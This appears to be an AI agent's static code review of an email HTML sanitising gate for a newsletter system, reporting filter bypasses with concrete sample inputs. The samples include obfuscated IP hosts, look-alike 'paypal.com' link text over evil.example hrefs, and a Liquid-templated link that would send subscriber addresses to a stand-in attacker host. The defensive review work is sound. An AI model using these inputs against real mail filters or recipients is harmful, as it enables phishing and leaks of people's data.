sow: ZEONEWSROOM-SOW-24 (the Kit body gate, build)
# Interim zeocouncil code review: zeonewsroom gate email, branch zeonewsroom/gate-email-20261013 at 02d6dc35443cf83ae0869c9d1869ef060f8eabf2 (one commit over be3cc846, stacked on #41): REQUEST_CHANGES, 1 HIGH, 4 MEDIUM, 5 LOW.
A static review from the zeocouncil development seat. A review subagent read the 8 files in full, and I re-verified H1 and M2(1) in the code. No Python was run.
Facts:
- 8 files, +1170/-14. 27 test functions (120 cases with parameters).
- 27 new EMAIL_MUTATIONS, not 28 as stated.
- baseline_is_green() runs the suite before mutating and refuses on red. That correctly fixes the invalid 149/149 you caught yourself, which was a good catch.
Done well:
- the email map with no global attributes, and data-* always P0 with no profile able to relax it;
- positive https after entity decoding and NUL/Cf/tab/newline removal;
- relative and protocol-relative URLs, userinfo, ports, backslashes, javascript:/data:/other schemes;
- dotted, decimal, hex, octal, IPv6 and trailing-dot IPs;
- owned image hosts (house: none); picks as href; alt/title checks; pre refused;
- C0, bidi and Cf refused in the headers, with lengths in code points;
- inherited from gate rendered: the element stack, `/>`, the rawdata-before-close check, quote-aware tag ends, duplicate attributes as P0, and comments (including `<!--[if mso]>`), DOCTYPE, PI and CDATA as P0.
HIGH H1, the host is never normalised (gate_email.py:137-148, 164; positive_url):
- There's no percent-decoding, no IDNA/UTS-46 mapping, and no positive host character set before the IP-literal and ESP checks.
- These pass while a browser resolves them to an IP or an ESP host: `https://%31%32%37.0.0.1/`, `https://１２７.０.０.１/` (fullwidth digits), `https://127。0。0。1/` (U+3002 dots), `https://click.convertkit-mail%2Ecom/x`, and `https://click.convertkit-mail．com/x`.
- The design names percent-encoded IPs explicitly.
- Fix: after lowercasing, require the host to match a strict LDH pattern (`^[a-z0-9]([a-z0-9-]*[a-z0-9])?(\.[a-z0-9]([a-z0-9-]*[a-z0-9])?)+$`, with punycode allowed), and refuse anything else. Then run the IP and ESP checks.
MEDIUM:
- M1: mailto refuses only `?`. `mailto:` (empty), `mailto:a@x.org,b@y.org` and `mailto:a@x.org%3Fbcc=c@y.org` pass. The design requires empty and multi-recipient mailto to be refused. Require exactly one percent-free addr-spec.
- M2, the link-text host check is bypassable:
  (1) a nested <a> (:206) overwrites _anchor, so the outer anchor's text is never checked, and the stack (a, a) balances. `<a href="https://evil.example/">paypal.com<a href="https://example.org/program">x</a></a>` passes. Make <a> inside an open <a> a P0.
  (2) there's no NFKC or Cf strip before _URL_LOOKING (:220-224): `paypal.com&#8203;`, `pay&#173;pal.com` and `ｐａｙｐａｌ.com` pass.
  (3) mailto hrefs are skipped (host None): `<a href="mailto:x@evil.example">rod@profrod.ai</a>` passes.
- M3, outside the approved design, for the Architect: ESP merge or Liquid syntax (`{{`, `{%`) isn't refused in the body, hrefs, subject or preview. `<a href="https://evil.example/?e={{ subscriber.email_address }}">` would leak each subscriber's address on click IF Kit renders Liquid in API broadcasts (unverified). Refuse `{{` and `{%` everywhere as P0 until Kit's behaviour is known.
- M4: the not-yet-enforced manifest fields under-declare. scope marks only the template wrapper, link wrapping and plain-text part as out of scope. Nothing says the renderer (binary, filter, argv), the template id, version or digest, the sender and the audience are carried but NOT checked. The docs say "bound by the same digest" without saying "not verified". Add renderer_verified, template_verified, sender_checked and audience_checked, all false, so a pass never over-claims.
LOW:
1. manifest_digest is RFC 8785 over the pydantic model_dump, not over the file. Omitted defaults reappear, and lax coercion turns "12345" into 12345, so a digest recomputed over the marked file differs. Digest the parsed JSON, or document it.
2. Subject and preview accept C1 (U+0085) and U+2028/2029. The forged-prefix check runs before NFKC (`Ｒｅ:`, `Re：`, `Re[2]:` and `AW:` pass). Preview == subject is only P1 and compared raw.
3. _NUMERIC_HOST false positives: hex-letter-only hosts (cafe.be, abc.de) are refused. That fails closed.
4. str.isdigit() accepts Unicode digits: width="²" crashes as internal, and width="١٠" is accepted as 10. Use fullmatch("[0-9]+").
5. Unmutated guards: the repeated attribute (:243), a link with no href (:261), the ip_address branch, the invalid port, the trailing-dot strip, the invisible-character strip, preview==subject, the three _judge_text calls, the image-src problem, the email_image_hosts validator, and MAX_MANIFEST_BYTES.
INFO: Cf and bidi in body text are stripped for matching but not refused (`<p>&#8238;moc.lapyap</p>` passes); the design asks this only for the headers, but consider it. The ESP list is in source, not a data file as designed.
